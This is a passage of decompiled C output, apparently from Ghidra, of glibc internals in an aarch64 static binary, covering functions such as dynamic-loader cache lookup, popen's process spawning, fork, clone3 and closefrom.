  pvVar4 = malloc(lVar2 + 1 + (uVar6 - 4) * lVar1);
  if (pvVar4 == (void *)0x0) {
    return;
  }
  _dl_dst_substitute(param_1,param_2,pvVar4);
  return;
}

// ---- _dl_get_origin @ 0041a480 ----
void * _dl_get_origin(void)

{
  long lVar1;
  void *pvVar2;
  undefined1 *puVar3;
  long lVar4;
  undefined1 local_1000 [4096];
  
  CallSupervisor(0);
  lVar4 = *(long *)PTR__dl_origin_path_0049fe50;
  if (lVar4 != 0) {
    lVar1 = thunk_FUN_00400290(0x4e,lVar4,"/proc/self/exe",local_1000,0x1000);
    pvVar2 = malloc(lVar1 + 1);
    if (pvVar2 != (void *)0x0) {
      lVar4 = thunk_FUN_00400290(pvVar2,lVar4,lVar1);
      puVar3 = (undefined1 *)(lVar4 + lVar1);
      if ((undefined1 *)((long)pvVar2 + 1) < puVar3) {
        do {
          if (puVar3[-1] != '/') break;
          puVar3 = puVar3 + -1;
        } while ((undefined1 *)((long)pvVar2 + 1) != puVar3);
      }
      *puVar3 = 0;
      return pvVar2;
    }
  }
  return (void *)0xffffffffffffffff;
}

// ---- _dl_load_cache_lookup @ 0041cc4c ----
char * _dl_load_cache_lookup(void)

{
  byte *pbVar1;
  byte *pbVar2;
  undefined *puVar3;
  long lVar4;
  long lVar5;
  char *pcVar6;
  byte *__addr;
  ulong uVar7;
  byte bVar8;
  byte bVar9;
  byte bVar10;
  byte bVar11;
  byte bVar12;
  byte bVar13;
  byte bVar14;
  byte bVar15;
  byte bVar16;
  byte bVar17;
  byte bVar18;
  byte bVar19;
  byte bVar20;
  byte bVar21;
  undefined8 uVar22;
  undefined1 auVar23 [16];
  undefined1 auVar24 [16];
  
  puVar3 = PTR__dl_debug_mask_0049fc18;
  if ((*(uint *)PTR__dl_debug_mask_0049fc18 & 1) != 0) {
    _dl_debug_printf(" search cache=%s\n","/etc/ld.so.cache");
  }
  if (cache == (byte *)0x0) {
    __addr = (byte *)_dl_sysdep_read_whole_file("/etc/ld.so.cache",&cachesize,1);
    if (__addr != (byte *)0xffffffffffffffff) {
      bVar8 = (byte)((ulong)_DAT_00469b50 >> 8);
      bVar9 = (byte)((ulong)_DAT_00469b50 >> 0x10);
      bVar10 = (byte)((ulong)_DAT_00469b50 >> 0x18);
      bVar11 = (byte)((ulong)_DAT_00469b50 >> 0x20);
      bVar12 = (byte)((ulong)_DAT_00469b50 >> 0x28);
      bVar13 = (byte)((ulong)_DAT_00469b50 >> 0x30);
      bVar14 = (byte)((ulong)_DAT_00469b50 >> 0x38);
      bVar15 = (byte)((ulong)_UNK_00469b58 >> 8);
      bVar16 = (byte)((ulong)_UNK_00469b58 >> 0x10);
      bVar17 = (byte)((ulong)_UNK_00469b58 >> 0x18);
      bVar18 = (byte)((ulong)_UNK_00469b58 >> 0x20);
      bVar19 = (byte)((ulong)_UNK_00469b58 >> 0x28);
      bVar20 = (byte)((ulong)_UNK_00469b58 >> 0x30);
      bVar21 = (byte)((ulong)_UNK_00469b58 >> 0x38);
      if (0x30 < cachesize) {
        auVar23[0] = *__addr ^ (byte)_DAT_00469b50;
        auVar23[1] = __addr[1] ^ bVar8;
        auVar23[2] = __addr[2] ^ bVar9;
        auVar23[3] = __addr[3] ^ bVar10;
        auVar23[4] = __addr[4] ^ bVar11;
        auVar23[5] = __addr[5] ^ bVar12;
        auVar23[6] = __addr[6] ^ bVar13;
        auVar23[7] = __addr[7] ^ bVar14;
        auVar23[8] = __addr[8] ^ (byte)_UNK_00469b58;
        auVar23[9] = __addr[9] ^ bVar15;
        auVar23[10] = __addr[10] ^ bVar16;
        auVar23[0xb] = __addr[0xb] ^ bVar17;
        auVar23[0xc] = __addr[0xc] ^ bVar18;
        auVar23[0xd] = __addr[0xd] ^ bVar19;
        auVar23[0xe] = __addr[0xe] ^ bVar20;
        auVar23[0xf] = __addr[0xf] ^ bVar21;
        auVar23 = NEON_umaxp(auVar23,auVar23,4);
        if (((auVar23._0_8_ != 0) || (*(int *)(__addr + 0x10) != 0x312e3165)) ||
           (cachesize / 0x18 - 2 < (ulong)*(uint *)(__addr + 0x14))) goto LAB_0041cd4c;
        pbVar1 = __addr;
        if ((__addr[0x1c] != 0) && ((__addr[0x1c] & 3) != 2)) {
          munmap(__addr,cachesize);
          cache = (byte *)0xffffffffffffffff;
          cache_new = (byte *)0xffffffffffffffff;
          return (char *)0x0;
        }
        goto LAB_0041cc8c;
      }
      if (0x10 < cachesize) {
LAB_0041cd4c:
        uVar22 = *(undefined8 *)__addr;
        if (((CONCAT17((byte)((ulong)uVar22 >> 0x38) ^ (byte)((ulong)DAT_00469940 >> 0x38),
                       CONCAT16((byte)((ulong)uVar22 >> 0x30) ^ (byte)((ulong)DAT_00469940 >> 0x30),
                                CONCAT15((byte)((ulong)uVar22 >> 0x28) ^
                                         (byte)((ulong)DAT_00469940 >> 0x28),
                                         CONCAT14((byte)((ulong)uVar22 >> 0x20) ^
                                                  (byte)((ulong)DAT_00469940 >> 0x20),
                                                  CONCAT13((byte)((ulong)uVar22 >> 0x18) ^
                                                           (byte)((ulong)DAT_00469940 >> 0x18),
                                                           CONCAT12((byte)((ulong)uVar22 >> 0x10) ^
                                                                    (byte)((ulong)DAT_00469940 >>
                                                                          0x10),
                                                                    CONCAT11((byte)((ulong)uVar22 >>
                                                                                   8) ^
                                                                             (byte)((ulong)
                                                  DAT_00469940 >> 8),
                                                  (byte)uVar22 ^ (byte)DAT_00469940))))))) == 0) &&
            (*(short *)(__addr + 8) == 0x2e37)) &&
           ((__addr[10] == 0x30 && ((ulong)*(uint *)(__addr + 0xc) <= (cachesize - 0x10) / 0xc)))) {
          uVar7 = (ulong)*(uint *)(__addr + 0xc) * 0xc + 0x17 & 0xfffffffffffffff8;
          pbVar1 = __addr + uVar7;
          if (uVar7 + 0x30 <= cachesize) {
            pbVar2 = __addr + uVar7;
            auVar24[0] = *pbVar2 ^ (byte)_DAT_00469b50;
            auVar24[1] = pbVar2[1] ^ bVar8;
            auVar24[2] = pbVar2[2] ^ bVar9;
            auVar24[3] = pbVar2[3] ^ bVar10;
            auVar24[4] = pbVar2[4] ^ bVar11;
            auVar24[5] = pbVar2[5] ^ bVar12;
            auVar24[6] = pbVar2[6] ^ bVar13;
            auVar24[7] = pbVar2[7] ^ bVar14;
            auVar24[8] = pbVar2[8] ^ (byte)_UNK_00469b58;
            auVar24[9] = pbVar2[9] ^ bVar15;
            auVar24[10] = pbVar2[10] ^ bVar16;
            auVar24[0xb] = pbVar2[0xb] ^ bVar17;
            auVar24[0xc] = pbVar2[0xc] ^ bVar18;
            auVar24[0xd] = pbVar2[0xd] ^ bVar19;
            auVar24[0xe] = pbVar2[0xe] ^ bVar20;
            auVar24[0xf] = pbVar2[0xf] ^ bVar21;
            auVar23 = NEON_umaxp(auVar24,auVar24,4);
            if ((auVar23._0_8_ == 0) && (*(int *)(pbVar1 + 0x10) == 0x312e3165)) {
              if ((pbVar1[0x1c] != 0) && ((pbVar1[0x1c] & 3) != 2)) {
                cache = (byte *)0xffffffffffffffff;
                cache_new = (byte *)0xffffffffffffffff;
                munmap(__addr,cachesize);
                if (cache == (byte *)0x0) {
                  __libc_assert_fail("cache != NULL","dl-cache.c",0x1ca,"_dl_load_cache_lookup");
                }
                goto LAB_0041cc84;
              }
              goto LAB_0041cc8c;
            }
          }
          cache_new = (byte *)0xffffffffffffffff;
          pbVar1 = cache_new;
          goto LAB_0041cc8c;
        }
      }
      munmap(__addr,cachesize);
    }
    cache = (byte *)0xffffffffffffffff;
  }
  else {
LAB_0041cc84:
    __addr = cache;
    pbVar1 = cache_new;
    if (cache == (byte *)0xffffffffffffffff) {
      return (char *)0x0;
    }
LAB_0041cc8c:
    cache_new = pbVar1;
    cache = __addr;
    if (cache_new == (byte *)0xffffffffffffffff) {
      lVar4 = (ulong)*(uint *)(cache + 0xc) * 0xc + 0x10;
      lVar4 = search_cache(cache + lVar4,(int)cachesize - (int)lVar4,cache + 0x10);
    }
    else {
      lVar4 = search_cache(cache_new,cachesize,cache_new + 0x30,*(undefined4 *)(cache_new + 0x14),
                           0x18);
    }
    if ((*(uint *)puVar3 & 1) == 0) {
      if (lVar4 != 0) {
LAB_0041ccbc:
        lVar5 = thunk_FUN_00400290(lVar4);
        pcVar6 = (char *)thunk_FUN_00400290(&stack0xffffffffffffffc0 +
                                            -(lVar5 + 0x10U & 0xfffffffffffffff0),lVar4,lVar5 + 1);
        pcVar6 = strdup(pcVar6);
        return pcVar6;
      }
    }
    else if (lVar4 != 0) {
      _dl_debug_printf("  trying file=%s\n",lVar4);
      goto LAB_0041ccbc;
    }
  }
  return (char *)0x0;
}

// ---- check_one_fd @ 0041e000 ----

void check_one_fd(undefined8 param_1,int param_2)

{
  code *pcVar1;
  int iVar2;
  char *pcVar3;
  long lVar4;
  uint local_70;
  long local_60;
  
  iVar2 = __fcntl64_nocancel(param_1,1);
  if ((iVar2 == -1) && (lVar4 = tpidr_el0, *(int *)(lVar4 + 0x28) == 9)) {
    if (param_2 == 0x8000) {
      pcVar3 = "/dev/null";
      lVar4 = 0x103;
    }
    else {
      lVar4 = 0x107;
      pcVar3 = "/dev/full";
    }
    iVar2 = __open64_nocancel(pcVar3,param_2,0);
    if (((((int)param_1 != iVar2) ||
         (iVar2 = fstat(iVar2,(stat *)&stack0xffffffffffffff80), iVar2 != 0)) ||
        ((local_70 & 0xf000) != 0x2000)) || (local_60 != lVar4)) {
      pcVar1 = (code *)SoftwareBreakpoint(1000,0x41e08c);
      (*pcVar1)();
    }
  }
  return;
}

// ---- __getrandom_fork_subprocess @ 0041eb40 ----

void __getrandom_fork_subprocess(void)

{
  grnd_alloc = 0;
  return;
}

// ---- __isoc23_strtoumax @ 0041f260 ----

void __isoc23_strtoumax(void)

{
  undefined8 uVar1;
  
  uVar1 = tpidr_el0;
  ____strtoull_l_internal();
  return;
}

// ---- __isoc23_strtoull_l @ 0041f760 ----

void __isoc23_strtoull_l(void)

{
  ____strtoull_l_internal();
  return;
}

// ---- _IO_proc_open @ 004251a0 ----

void _IO_proc_open(uint *param_1,undefined8 param_2,char *param_3)

{
  uint uVar1;
  long lVar2;
  bool bVar3;
  undefined *puVar4;
  uint *puVar5;
  char cVar6;
  int iVar7;
  int iVar8;
  uint __fd;
  uint uVar9;
  long lVar10;
  uint __fd_00;
  long lVar11;
  code *local_108;
  undefined8 uStack_100;
  uint local_e8 [2];
  char *local_e0;
  undefined *puStack_d8;
  undefined *local_d0;
  undefined8 uStack_c8;
  undefined8 local_c0;
  posix_spawn_file_actions_t pStack_b8;
  long local_68;
  
  cVar6 = *param_3;
  local_68 = *(long *)PTR___stack_chk_guard_0049fb78;
  uVar9 = 0;
  if (cVar6 == '\0') {
LAB_0042520c:
    lVar11 = tpidr_el0;
    *(undefined4 *)(lVar11 + 0x28) = 0x16;
  }
  else {
    bVar3 = false;
    lVar11 = 0;
    do {
      param_3 = param_3 + 1;
      if (cVar6 == 'r') {
        lVar11 = 1;
      }
      else if (cVar6 == 'w') {
        uVar9 = 1;
      }
      else {
        if (cVar6 != 'e') goto LAB_0042520c;
        bVar3 = true;
      }
      cVar6 = *param_3;
    } while (cVar6 != '\0');
    __fd_00 = (uint)lVar11;
    if (__fd_00 == uVar9) goto LAB_0042520c;
    if (param_1[0x1c] == 0xffffffff) {
      iVar7 = pipe2((int *)local_e8,0x80000);
      if (-1 < iVar7) {
        uVar9 = 4;
        if (__fd_00 != 0) {
          uVar9 = 8;
        }
        uVar1 = __fd_00 ^ 1;
        posix_spawn_file_actions_init(&pStack_b8);
        __fd = local_e8[lVar11];
        if (__fd == __fd_00) {
          __fd = fcntl(__fd_00,0x406,0);
          if (-1 < (int)__fd) {
            __close_nocancel(local_e8[lVar11]);
            local_e8[lVar11] = __fd;
            goto LAB_004252d0;
          }
        }
        else {
LAB_004252d0:
          iVar7 = posix_spawn_file_actions_adddup2(&pStack_b8,__fd,__fd_00);
          puVar4 = PTR___libc_single_threaded_0049fb98;
          if (iVar7 == 0) {
            local_108 = unlock;
            uStack_100 = 0;
            __libc_cleanup_push_defer();
            lVar2 = tpidr_el0;
            lVar10 = lVar2 + -0x720;
            puVar5 = proc_file_chain;
            if ((*puVar4 == '\0') || (DAT_004a7240 != 0)) {
              if (lVar10 == DAT_004a7240) {
                DAT_004a723c = DAT_004a723c + 1;
                lVar10 = DAT_004a7240;
              }
              else {
                iVar7 = __aarch64_cas4_acq(0,1,&proc_file_chain_lock);
                puVar5 = proc_file_chain;
                if (iVar7 != 0) {
                  __lll_lock_wait_private(&proc_file_chain_lock);
                  puVar5 = proc_file_chain;
                }
              }
            }
            else {
              proc_file_chain_lock = 1;
            }
            for (; DAT_004a7240 = lVar10, puVar5 != (uint *)0x0; puVar5 = *(uint **)(puVar5 + 0x3a))
            {
              if ((__fd_00 != puVar5[0x1c]) &&
                 (iVar7 = posix_spawn_file_actions_addclose(&pStack_b8,puVar5[0x1c]), iVar7 != 0))
              goto LAB_00425428;
              lVar10 = DAT_004a7240;
            }
            local_e0 = "sh";
            puStack_d8 = &DAT_00465bc0;
            local_d0 = &DAT_00465bc8;
            local_c0 = 0;
            uStack_c8 = param_2;
            iVar7 = posix_spawn((pid_t *)(param_1 + 0x38),"/bin/sh",&pStack_b8,
                                (posix_spawnattr_t *)0x0,&local_e0,*(char ***)PTR_environ_0049fcb0);
            if (iVar7 == 0) {
              __close_nocancel(local_e8[lVar11]);
              if (!bVar3) {
                fcntl(local_e8[uVar1],2,0);
              }
              param_1[0x1c] = local_e8[uVar1];
              puVar5 = param_1;
              *(uint **)(param_1 + 0x3a) = proc_file_chain;
              proc_file_chain = puVar5;
            }
LAB_00425428:
            if (*puVar4 == '\0') {
              if (DAT_004a723c != 0) goto LAB_004254a4;
              DAT_004a7240 = 0;
              iVar8 = __aarch64_swp4_rel(0,&proc_file_chain_lock);
              if (1 < iVar8) {
                __lll_lock_wake_private(&proc_file_chain_lock);
              }
            }
            else if (DAT_004a723c == 0) {
              proc_file_chain_lock = 0;
              DAT_004a7240 = 0;
            }
            else {
LAB_004254a4:
              DAT_004a723c = DAT_004a723c + -1;
            }
            __libc_cleanup_pop_restore(&local_108);
            posix_spawn_file_actions_destroy(&pStack_b8);
            if (iVar7 == 0) {
              *param_1 = *param_1 & 0xfffffff3 | uVar9;
              goto LAB_00425224;
            }
            *(int *)(lVar2 + 0x28) = iVar7;
          }
        }
        __close_nocancel(local_e8[(int)__fd_00]);
        __close_nocancel(local_e8[uVar1]);
      }
    }
  }
  param_1 = (uint *)0x0;
LAB_00425224:
  if (local_68 - *(long *)PTR___stack_chk_guard_0049fb78 == 0) {
    return;
  }
  __stack_chk_fail(param_1,PTR___stack_chk_guard_0049fb78,0,
                   local_68 - *(long *)PTR___stack_chk_guard_0049fb78);
}

// ---- _Fork @ 0042e6a0 ----
undefined8 _Fork(void)

{
  undefined8 uVar1;
  undefined1 auStack_30 [8];
  long local_28;
  
  local_28 = *(long *)PTR___stack_chk_guard_0049fb78;
  __abort_lock_rdlock(auStack_30,PTR___stack_chk_guard_0049fb78,0);
  uVar1 = tpidr_el0;
  CallSupervisor(0);
  __abort_lock_unlock(auStack_30,0);
  if (local_28 - *(long *)PTR___stack_chk_guard_0049fb78 != 0) {
    __stack_chk_fail(PTR___stack_chk_guard_0049fb78,0,
                     local_28 - *(long *)PTR___stack_chk_guard_0049fb78);
  }
  return 0x1200011;
}

// ---- __clone3 @ 00431e80 ----

long __clone3(long param_1,undefined8 param_2,code *param_3,undefined8 param_4)

{
  undefined1 *puVar1;
  byte bVar2;
  int iVar3;
  int iVar4;
  long lVar5;
  __off64_t _Var6;
  uint uVar7;
  undefined1 *puVar8;
  byte *pbVar9;
  bool bVar10;
  undefined1 *puVar11;
  ulong uVar12;
  undefined1 auVar13 [12];
  undefined1 auStack_448 [16];
  ushort uStack_438;
  byte bStack_435;
  long lStack_48;
  undefined8 uStack_40;
  undefined8 uStack_38;
  
  lVar5 = -0x16;
  if ((param_1 == 0) || (param_3 == (code *)0x0)) {
LAB_00431eb8:
    lVar5 = __syscall_error(lVar5);
    return lVar5;
  }
  CallSupervisor(0);
  if (param_1 != 0) {
    lVar5 = param_1;
    if (-1 < param_1) {
      return param_1;
    }
    goto LAB_00431eb8;
  }
  auVar13 = (*param_3)(0x1b3,param_4);
  CallSupervisor(0);
  uStack_40 = 0;
  uStack_38 = 0x431ecc;
  uVar12 = auVar13._0_8_ & 0xffffffff;
  lStack_48 = *(long *)PTR___stack_chk_guard_0049fb78;
  iVar3 = __open64_nocancel(0x5d,"/proc/self/fd/",0x4000,0);
  if (iVar3 == -1) {
    lVar5 = tpidr_el0;
    if ((auVar13._8_4_ & 0xff &
        (uint)(*(int *)(lVar5 + 0x28) - 0x17U < 2 || *(int *)(lVar5 + 0x28) == 0xc)) != 0) {
      if (auVar13._0_4_ != 0x7fffffff) {
        while( true ) {
          iVar3 = __close_nocancel(uVar12);
          if (iVar3 == 0) break;
          if (((iVar3 == -1) && (*(int *)(lVar5 + 0x28) != 9)) ||
             (uVar7 = (int)uVar12 + 1, uVar12 = (ulong)uVar7, uVar7 == 0x7fffffff)) break;
        }
      }
      iVar3 = __open64_nocancel("/proc/self/fd/",0x4000,0);
      if (iVar3 != -1) goto LAB_00431f38;
    }
    lVar5 = 0;
  }
  else {
LAB_00431f38:
LAB_00431f40:
    do {
      lVar5 = getdents64(iVar3,auStack_448,0x400);
      if (lVar5 == -1) break;
      if (lVar5 == 0) {
        lVar5 = 1;
        goto LAB_00432080;
      }
      puVar1 = auStack_448 + lVar5;
      bVar10 = false;
      puVar11 = auStack_448 + uStack_438;
      puVar8 = auStack_448;
      bVar2 = bStack_435;
      if (bStack_435 == 0x2e) goto LAB_00431fec;
      while( true ) {
        uVar7 = bVar2 - 0x30;
        iVar4 = 0;
        if (uVar7 < 10) {
          pbVar9 = puVar8 + 0x13;
          do {
            pbVar9 = pbVar9 + 1;
            iVar4 = uVar7 + iVar4 * 10;
            uVar7 = *pbVar9 - 0x30;
          } while (uVar7 < 10);
        }
        if (iVar3 == iVar4 || iVar4 < auVar13._0_4_) goto LAB_00431fec;
        __close_nocancel();
        if (puVar1 == puVar11) break;
        bVar10 = true;
        puVar8 = puVar11;
        while( true ) {
          bVar2 = puVar8[0x13];
          puVar11 = puVar8 + *(ushort *)(puVar8 + 0x10);
          if (bVar2 != 0x2e) break;
LAB_00431fec:
          puVar8 = puVar11;
          if (puVar1 == puVar11) {
            if (bVar10) goto LAB_00431ff8;
            goto LAB_00431f40;
          }
        }
      }
LAB_00431ff8:
      _Var6 = lseek64(iVar3,0,0);
    } while (-1 < _Var6);
    lVar5 = 0;
LAB_00432080:
    __close_nocancel(iVar3);
  }
  if (lStack_48 - *(long *)PTR___stack_chk_guard_0049fb78 == 0) {
    return lVar5;
  }
  __stack_chk_fail(PTR___stack_chk_guard_0049fb78,0,
                   lStack_48 - *(long *)PTR___stack_chk_guard_0049fb78);
}

// ---- thread_start @ 00431ec0 ----

undefined8 thread_start(void)

{
  undefined1 *puVar1;
  byte bVar2;
  int iVar3;
  int iVar4;
  long lVar5;
  __off64_t _Var6;
  uint uVar7;
  undefined1 *puVar8;
  byte *pbVar9;
  bool bVar10;
  code *in_x11;
  undefined1 *puVar11;
  undefined8 uVar12;
  ulong uVar13;
  undefined1 auVar14 [12];
  undefined1 auStack_448 [16];
  ushort uStack_438;
  byte bStack_435;
  long lStack_48;
  undefined8 uStack_40;
  undefined8 uStack_38;
  
  auVar14 = (*in_x11)();
  CallSupervisor(0);
  uStack_40 = 0;
  uStack_38 = 0x431ecc;
  uVar13 = auVar14._0_8_ & 0xffffffff;
  lStack_48 = *(long *)PTR___stack_chk_guard_0049fb78;
  iVar3 = __open64_nocancel(0x5d,"/proc/self/fd/",0x4000,0);
  if (iVar3 == -1) {
    lVar5 = tpidr_el0;
    if ((auVar14._8_4_ & 0xff &
        (uint)(*(int *)(lVar5 + 0x28) - 0x17U < 2 || *(int *)(lVar5 + 0x28) == 0xc)) != 0) {
      if (auVar14._0_4_ != 0x7fffffff) {
        while( true ) {
          iVar3 = __close_nocancel(uVar13);
          if (iVar3 == 0) break;
          if (((iVar3 == -1) && (*(int *)(lVar5 + 0x28) != 9)) ||
             (uVar7 = (int)uVar13 + 1, uVar13 = (ulong)uVar7, uVar7 == 0x7fffffff)) break;
        }
      }
      iVar3 = __open64_nocancel("/proc/self/fd/",0x4000,0);
      if (iVar3 != -1) goto LAB_00431f38;
    }
    uVar12 = 0;
  }
  else {
LAB_00431f38:
LAB_00431f40:
    do {
      lVar5 = getdents64(iVar3,auStack_448,0x400);
      if (lVar5 == -1) break;
      if (lVar5 == 0) {
        uVar12 = 1;
        goto LAB_00432080;
      }
      puVar1 = auStack_448 + lVar5;
      bVar10 = false;
      puVar11 = auStack_448 + uStack_438;
      puVar8 = auStack_448;
      bVar2 = bStack_435;
      if (bStack_435 == 0x2e) goto LAB_00431fec;
      while( true ) {
        uVar7 = bVar2 - 0x30;
        iVar4 = 0;
        if (uVar7 < 10) {
          pbVar9 = puVar8 + 0x13;
          do {
            pbVar9 = pbVar9 + 1;
            iVar4 = uVar7 + iVar4 * 10;
            uVar7 = *pbVar9 - 0x30;
          } while (uVar7 < 10);
        }
        if (iVar3 == iVar4 || iVar4 < auVar14._0_4_) goto LAB_00431fec;
        __close_nocancel();
        if (puVar1 == puVar11) break;
        bVar10 = true;
        puVar8 = puVar11;
        while( true ) {
          bVar2 = puVar8[0x13];
          puVar11 = puVar8 + *(ushort *)(puVar8 + 0x10);
          if (bVar2 != 0x2e) break;
LAB_00431fec:
          puVar8 = puVar11;
          if (puVar1 == puVar11) {
            if (bVar10) goto LAB_00431ff8;
            goto LAB_00431f40;
          }
        }
      }
LAB_00431ff8:
      _Var6 = lseek64(iVar3,0,0);
    } while (-1 < _Var6);
    uVar12 = 0;
LAB_00432080:
    __close_nocancel(iVar3);
  }
  if (lStack_48 - *(long *)PTR___stack_chk_guard_0049fb78 == 0) {
    return uVar12;
  }
  __stack_chk_fail(PTR___stack_chk_guard_0049fb78,0,
                   lStack_48 - *(long *)PTR___stack_chk_guard_0049fb78);
}

// ---- __closefrom_fallback @ 00431ee0 ----

undefined8 __closefrom_fallback(int param_1,byte param_2)

{
  undefined1 *puVar1;
  byte bVar2;
  int iVar3;
  int iVar4;
  long lVar5;
  __off64_t _Var6;
  uint uVar7;
  undefined1 *puVar8;
  byte *pbVar9;
  bool bVar10;
  undefined1 *puVar11;
  undefined8 uVar12;
  undefined1 auStack_448 [16];
  ushort local_438;
  byte local_435;
  long local_48;
  
  local_48 = *(long *)PTR___stack_chk_guard_0049fb78;
  iVar3 = __open64_nocancel("/proc/self/fd/",0x4000,0);
  if (iVar3 == -1) {
    lVar5 = tpidr_el0;
    if ((param_2 & (*(int *)(lVar5 + 0x28) - 0x17U < 2 || *(int *)(lVar5 + 0x28) == 0xc)) != 0) {
      iVar3 = param_1;
      if (param_1 != 0x7fffffff) {
        while (iVar4 = __close_nocancel(iVar3), iVar4 != 0) {
          if (((iVar4 == -1) && (*(int *)(lVar5 + 0x28) != 9)) ||
             (iVar3 = iVar3 + 1, iVar3 == 0x7fffffff)) break;
        }
      }
      iVar3 = __open64_nocancel("/proc/self/fd/",0x4000,0);
      if (iVar3 != -1) goto LAB_00431f38;
    }
    uVar12 = 0;
  }
  else {
LAB_00431f38:
LAB_00431f40:
    do {
      lVar5 = getdents64(iVar3,auStack_448,0x400);
      if (lVar5 == -1) break;
      if (lVar5 == 0) {
        uVar12 = 1;
        goto LAB_00432080;
      }
      puVar1 = auStack_448 + lVar5;
      bVar10 = false;
      puVar11 = auStack_448 + local_438;
      puVar8 = auStack_448;
      bVar2 = local_435;
      if (local_435 == 0x2e) goto LAB_00431fec;
      while( true ) {
        uVar7 = bVar2 - 0x30;
        iVar4 = 0;
        if (uVar7 < 10) {
          pbVar9 = puVar8 + 0x13;
          do {
            pbVar9 = pbVar9 + 1;
            iVar4 = uVar7 + iVar4 * 10;
            uVar7 = *pbVar9 - 0x30;
          } while (uVar7 < 10);
        }
        if (iVar3 == iVar4 || iVar4 < param_1) goto LAB_00431fec;
        __close_nocancel();
        if (puVar1 == puVar11) break;
        bVar10 = true;
        puVar8 = puVar11;
        while( true ) {
          bVar2 = puVar8[0x13];
          puVar11 = puVar8 + *(ushort *)(puVar8 + 0x10);
          if (bVar2 != 0x2e) break;
LAB_00431fec:
          puVar8 = puVar11;
          if (puVar1 == puVar11) {
            if (bVar10) goto LAB_00431ff8;
            goto LAB_00431f40;
          }
        }
      }
LAB_00431ff8:
      _Var6 = lseek64(iVar3,0,0);
    } while (-1 < _Var6);
    uVar12 = 0;
LAB_00432080:
    __close_nocancel(iVar3);
  }
  if (local_48 - *(long *)PTR___stack_chk_guard_0049fb78 == 0) {
    return uVar12;
  }
  __stack_chk_fail(PTR___stack_chk_guard_0049fb78,0,
                   local_48 - *(long *)PTR___stack_chk_guard_0049fb78);
}

// ---- __readonly_area @ 00432140 ----

void __readonly_area(ulong param_1,long param_2)

{
  char *pcVar1;
  char *pcVar2;
  ulong uVar3;
  uint uVar4;
  char cVar5;
  FILE *__stream;
  __ssize_t _Var6;
  ulong uVar7;
  ulong uVar8;
  undefined8 uVar9;
  long lVar10;
  char *local_88;
  size_t sStack_80;
  char *local_78;
  char *local_70;
  long local_68;
  
  local_68 = *(long *)PTR___stack_chk_guard_0049fb78;
  __stream = fopen64("/proc/self/maps","rce");
  if (__stream == (FILE *)0x0) {
    lVar10 = tpidr_el0;
    if ((*(uint *)(lVar10 + 0x28) < 0x19) &&
       ((0x1002004UL >> ((ulong)*(uint *)(lVar10 + 0x28) & 0x3f) & 1) != 0)) goto LAB_0043233c;
  }
  else {
    uVar4 = __stream->_flags;
    __stream->_flags = uVar4 | 0x8000;
    local_88 = (char *)0x0;
    sStack_80 = 0;
    pcVar2 = local_70;
    if ((uVar4 >> 4 & 1) == 0) {
      uVar3 = param_1 + param_2;
      do {
        _Var6 = getdelim(&local_88,&sStack_80,10,__stream);
        pcVar2 = local_70;
        if ((((_Var6 < 1) ||
             (uVar7 = __isoc23_strtoumax(local_88,&local_78,0x10), pcVar2 = local_70,
             local_78 == local_88)) ||
            (pcVar1 = local_78 + 1, cVar5 = *local_78, local_78 = pcVar1, cVar5 != '-')) ||
           ((uVar8 = __isoc23_strtoumax(pcVar1,&local_70,0x10), pcVar2 = local_70,
            local_70 == local_78 || (pcVar2 = local_70 + 1, *local_70 != ' ')))) break;
        if (uVar7 < uVar3 && param_1 < uVar8) {
          pcVar2 = local_70 + 2;
          if ((local_70[1] == 'r') && (pcVar2 = local_70 + 3, local_70[2] == '-')) {
            if (param_1 < uVar7 || uVar8 < uVar3) {
              if (param_1 < uVar7) {
                lVar10 = param_2 - uVar3;
                param_2 = (param_2 + uVar7) - uVar8;
                if (uVar3 <= uVar8) {
                  param_2 = lVar10 + uVar7;
                }
              }
              else {
                param_2 = (param_1 + param_2) - uVar8;
              }
              if (param_2 != 0) goto LAB_00432298;
            }
            local_70 = pcVar2;
            fclose(__stream);
            free(local_88);
            uVar9 = 1;
            goto LAB_004322c4;
          }
          break;
        }
LAB_00432298:
        local_70 = pcVar2;
        pcVar2 = local_70;
      } while (((uint)__stream->_flags >> 4 & 1) == 0);
    }
    local_70 = pcVar2;
    fclose(__stream);
    free(local_88);
    if (param_2 == 0) {
LAB_0043233c:
      uVar9 = 1;
      goto LAB_004322c4;
    }
  }
  uVar9 = 0xffffffff;
LAB_004322c4:
  if (local_68 - *(long *)PTR___stack_chk_guard_0049fb78 == 0) {
    return;
  }
  __stack_chk_fail(uVar9,PTR___stack_chk_guard_0049fb78,0,
                   local_68 - *(long *)PTR___stack_chk_guard_0049fb78);
}

// ---- register_printf_modifier @ 00449360 ----

undefined4 register_printf_modifier(uint *param_1)

{
  long lVar1;
  int iVar2;
  undefined8 *puVar3;
  uint uVar4;
  undefined4 uVar5;
  uint *puVar6;
  
  uVar4 = *param_1;
  puVar6 = param_1;
  if (uVar4 == 0) {
LAB_00449394:
    uVar5 = 0x16;
LAB_00449398:
    lVar1 = tpidr_el0;
    *(undefined4 *)(lVar1 + 0x28) = uVar5;
    return 0xffffffff;
  }
  do {
    if (0xff < uVar4) goto LAB_00449394;
    puVar6 = puVar6 + 1;
    uVar4 = *puVar6;
  } while (uVar4 != 0);
  if (next_bit - 0x10 < 8) {
    uVar5 = 0x1c;
    goto LAB_00449398;
  }
  iVar2 = __aarch64_cas4_acq(0,1,&lock);
  if (iVar2 != 0) {
    __lll_lock_wait_private(&lock);
  }
  if ((__printf_modifier_table != (void *)0x0) ||
     (__printf_modifier_table = calloc(0xff,8), __printf_modifier_table != (void *)0x0)) {
    puVar3 = (undefined8 *)malloc(((long)puVar6 - (long)param_1) + 0x10);
    if (puVar3 != (undefined8 *)0x0) {
      uVar4 = next_bit & 0x1f;
      next_bit = next_bit + 1;
      *puVar3 = *(undefined8 *)((long)__printf_modifier_table + ((ulong)*param_1 & 0xff) * 8);
      *(int *)(puVar3 + 1) = 1 << (ulong)uVar4;
      wmemcpy((wchar_t *)((long)puVar3 + 0xc),(wchar_t *)(param_1 + 1),
              (long)puVar6 - (long)param_1 >> 2);
      uVar5 = *(undefined4 *)(puVar3 + 1);
      *(undefined8 **)((long)__printf_modifier_table + (ulong)(byte)*param_1 * 8) = puVar3;
      goto LAB_0044946c;
    }
  }
  uVar5 = 0xffffffff;
LAB_0044946c:
  iVar2 = __aarch64_swp4_rel(0,&lock);
  if (1 < iVar2) {
    __lll_lock_wake_private(&lock);
    return uVar5;
  }
  return uVar5;
}

// ---- __handle_registered_modifier_mb @ 004494e4 ----

undefined8 __handle_registered_modifier_mb(undefined8 *param_1,long param_2)

